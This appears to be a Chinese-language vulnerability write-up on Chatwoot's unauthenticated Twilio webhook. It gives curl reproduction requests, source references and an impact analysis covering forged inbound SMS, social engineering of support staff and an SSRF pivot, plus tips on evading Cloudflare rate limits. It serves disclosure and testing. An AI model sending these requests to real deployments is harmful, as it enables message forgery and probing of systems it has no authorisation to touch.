# Chatwoot Twilio 入站 webhook 未授权（无 X-Twilio-Signature 校验）

## 适用面 / 前置
- Chatwoot 4.18.0（源码核对：4.19.1 同文件逐字节一致，两个版本均受影响）
- 站点暴露 `/twilio/callback`（Rails 路由，仅 POST 注册）
- 匿名可达即可；Cloudflare 前置不影响（普通 form POST 能过）
- **真正落库的额外前提**：知道该部署 Twilio 通道的 `AccountSid` + `To`（或 `MessagingServiceSid`）

## 复现（4 组请求，缺一不可）

```bash
B=https://support.example.com

# 0) 阴性对照：随机路径，确认 404 是应用兜底页
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST "$B/api/v1/zzzz_nope_4798" \
  -H 'Content-Type: application/x-www-form-urlencoded'
# 期望: 404 3378

# 1) 完整 Twilio 形 payload，无 X-Twilio-Signature
curl -sS -i -X POST "$B/twilio/callback" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'AccountSid=x&From=%2B15550001111&Body=zz1&MessageSid=SM4798a&NumMedia=0'
# 期望: HTTP/2 204，空体（无 x-runtime、无错误页）

# 2) 完全空 body —— 证明验签不在请求入口
curl -sS -i -X POST "$B/twilio/callback" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data ''
# 期望: 204 空体

# 3) 同族对照（关键：证明不是"全家都放行"或代理兜底）
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST "$B/webhooks/whatsapp/%2B15550001111" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'Body=zz&From=%2B1555&AccountSid=x'
# 期望: 401 0   ← 该控制器有 before_action :verify_meta_signature!

curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST "$B/webhooks/sms/%2B15550001111" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 'x=1'
# 实测: 200 0

curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST "$B/webhooks/telegram/x" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 'x=1'
# 实测: 200 0

# 4) GET 同路径，排除 GET 兜底
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' "$B/twilio/callback"
# 期望: 404 3378
```

## 源码依据（chatwoot v4.18.0）

`app/controllers/twilio/callback_controller.rb`：

```ruby
def create
  Webhooks::TwilioEventsJob.perform_later(permitted_params.to_unsafe_hash)
  head :no_content
end
```

- 无 `before_action`、无 `Twilio::RequestValidator`、无任何签名头读取
- 该文件在 v4.18.0 与 v4.19.1 之间 diff 为空

处理链（同样两版本一致）：

- `app/jobs/webhooks/twilio_events_job.rb`：`Body` / `MediaUrl0` / `location` 缺失时静默 `return`
- `app/services/twilio/incoming_message_service.rb`：用 `MessagingServiceSid` 或 `(AccountSid + To)` 查 `Channel::TwilioSms`；查不到只 `Rails.logger.warn` 后 `return`；命中才建 contact / conversation / message

也就是说 **入口全放行，闸门在 service 层查通道**——这解释了为什么任意 payload 都 204，但没有通道参数就不会落库。

## 影响与升级路径
- 现状（无通道参数）：仅证明匿名投递面存在，无回显、无落库证据，定级 low
- 拿到 `AccountSid + To`（或 `MessagingServiceSid`）后：可零密钥向对应客服 inbox 注入伪造入站短信 → 社工客服、伪造工单、污染会话
- `MediaUrl0` 在通道命中时会触发服务端下载该 URL → 可作 SSRF / 出网探测跳板（需通道命中）

## 失败 / 误判排查
| 现象 | 含义 |
|---|---|
| 401 / 403 | 该部署已加验签（补丁/反向代理校验），结论不成立 |
| 405 / 404 | 路由未注册（未配 Twilio，或路径被改写，如 `/api/v1/twilio/callback`） |
| 同路径 GET 也 200 HTML、随机路径也 200 | 反向代理/SPA 兜底，204 不代表处理器执行；必须用随机路径阴性对照 |
| 204 但目标 inbox 无消息 | 正常：异步 job + 未知通道参数；不代表漏洞不存在，也不代表可利用落库 |
| 429 / 挑战页 | Cloudflare 前置风控，降低频率或换出口后再测 |
